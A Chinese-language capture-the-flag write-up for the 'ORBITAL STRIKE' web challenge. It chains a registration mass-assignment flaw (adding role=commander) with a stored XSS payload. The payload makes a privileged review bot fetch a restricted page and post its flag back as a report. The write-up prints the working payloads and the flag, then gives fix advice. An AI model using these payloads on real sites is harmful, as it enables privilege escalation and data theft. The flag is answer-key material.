# ORBITAL STRIKE Web Writeup

## 题目信息

进入题目后，首页提示：

> There is a secret in `/bossboard.php`

首页功能主要有：

- 注册 / 登录
- 游戏页面 `/game.php`
- 排行榜 `/leaderboard.php`
- 指挥中心 `/dashboard.php`
- 报告页面 `/report.php`

------

## 解题思路总览

这题真正的利用链不是单点，而是 **两段式**：

1. 注册接口存在 Mass Assignment
   - 注册时额外加入 `role=commander`
   - 成功获得 commander 权限，进入 `/dashboard.php`
2. 报告功能存在 Stored XSS
   - 普通用户提交恶意 report
   - 等 `COMMANDER_ZERO` / bot 审核时执行 JS
   - 利用其权限访问 `/bossboard.php`
   - 再把页面内容写回 report
   - 最终在 `/dashboard.php` 中拿到 flag

------

# 一、信息收集

## 1. 访问 `/bossboard.php`

直接访问 `/bossboard.php`，返回：

```
This terminal is restricted to COMMANDER_ZERO.
```

说明：

- `/bossboard.php` 不是普通登录用户可访问
- 也不是普通 commander 就能进
- 需要满足更高权限，或者身份就是 `COMMANDER_ZERO`

------

## 2. 分析 `/game.php` 与 `/js/game.js`

在 `/game.php` 里发现前端脚本 `/js/game.js`。
 进一步查看 JS，找到分数提交逻辑：

```
function sendScore() {
    if (scoreSent) return;
    scoreSent = true;
    var xhr = new XMLHttpRequest();
    xhr.open('POST', '/submit_score.php');
    xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    xhr.send('score=' + score);
}
```

第一眼会怀疑：

- 分数由前端控制
- 可以伪造高分
- 也许能通过分数进入 `bossboard`

于是尝试手工 POST：

```
POST /submit_score.php
Content-Type: application/x-www-form-urlencoded

score=123456789
```

服务端会自动修正为 `10000`，说明：

- 分数接口虽然可控，但有服务端限制
- **不能直接靠伪造超高分拿到 `/bossboard.php` 权限**

因此，这条线不是最终解法。

------

# 二、发现注册接口参数污染

注册时抓包，原始请求类似：

```
POST /register.php
Content-Type: application/x-www-form-urlencoded

username=test&password=123456
```

在请求体中手工加入：

```
role=commander
```

最终请求例如：

```
POST /register.php
Content-Type: application/x-www-form-urlencoded

username=test123&password=123456&role=commander
```

注册成功后登录，发现：

- 可以进入原本无法访问的 `/dashboard.php`

这说明注册接口存在 **Mass Assignment / 参数注入** 问题，后端错误地信任了客户端提交的 `role` 字段。

------

# 三、分析 `/dashboard.php` 和 `/report.php`

进入 `/dashboard.php` 后，页面内容显示：

- `COMMAND CENTER`
- `Pilot incident reports and communications`

同时 `/report.php` 页面允许提交报告给 `COMMANDER_ZERO review`。

这说明系统逻辑大致是：

- 普通用户提交 report
- 高权限用户 / `COMMANDER_ZERO` 在 dashboard 中查看 report

于是可以联想到：

## 核心利用点

如果 report 内容在 dashboard 中渲染不安全，
 就可能触发 **Stored XSS**。

------

# 四、验证 Stored XSS

先提交一个简单 payload 测试：

```
<img src=x onerror=alert(1)>
```

然后在 `/dashboard.php` 中查看，成功弹窗。

说明：

- report 内容没有被安全过滤
- 存在 **Stored XSS**
- 只要 `COMMANDER_ZERO` 查看这条 report，就会执行我们的 JS

这时思路就很清晰了：

> 利用 `COMMANDER_ZERO` 的浏览器上下文，去请求 `/bossboard.php`，再把结果写回 report。

------

# 五、最终利用

提交以下 payload 到 `/report.php`：

```
<img src=x onerror="fetch('/bossboard.php').then(r=>r.text()).then(t=>{let m=t.match(/SoterCTF\{[^}]+\}/);fetch('/report.php',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'content='+encodeURIComponent(m?m[0]:'NOFLAG:'+t.slice(0,500))})})">
```

------

## Payload 原理

当 `COMMANDER_ZERO` / bot 打开这条 report 时：

1. `onerror` 触发
2. 以当前高权限身份 `fetch('/bossboard.php')`
3. 读取页面 HTML
4. 用正则匹配 flag：

```
/SoterCTF\{[^}]+\}/
```

5. 再自动发送一条新的 report，把 flag 写回系统

   ```
   SoterCTF{bc9bffcd87f0608fef824a61b5961e3f}
   ```

------

# 六、拿到 flag

之后使用已经提权为 `commander` 的账号访问 `/dashboard.php`，
 就能看到 bot 自动回写的新报告内容，其中包含 flag。

------

# 七、漏洞链总结

这题的完整漏洞链如下：

## 1. 注册接口 Mass Assignment

用户可在注册时任意设置：

```
role=commander
```

导致权限提升到 commander，成功进入 `/dashboard.php`。

## 2. 报告功能 Stored XSS

report 内容未做输出过滤，导致 dashboard 查看时执行任意 JS。

## 3. 利用高权限用户上下文读取敏感页面

借助 `COMMANDER_ZERO` / bot 的身份访问：

```
/bossboard.php
```

## 4. 回写数据实现 flag 外带

通过同源请求再次 POST `/report.php`，把 flag 回写到系统中。

------

# 八、最终结论

这题的关键不是刷分，也不是排行榜，而是：

- **先通过注册参数污染提权到 commander**
- **再通过 report 的 Stored XSS 借用 COMMANDER_ZERO 身份读取 bossboard**

属于一道比较典型的 **组合漏洞题**：

> Mass Assignment + Stored XSS + Privileged Bot Review

------

# 九、修复建议

## 针对注册接口

- 后端必须白名单接收字段
- 禁止客户端直接控制 `role`、`clearance`、`rank` 等敏感属性

## 针对 report 输出

- 对用户输入进行 HTML 转义
- 使用安全模板渲染
- 配置 CSP，降低 XSS 风险

## 针对敏感页面

- `/bossboard.php` 不应仅依赖前端/bot上下文保护
- 应加强服务端鉴权，并避免敏感内容被同源脚本轻易读取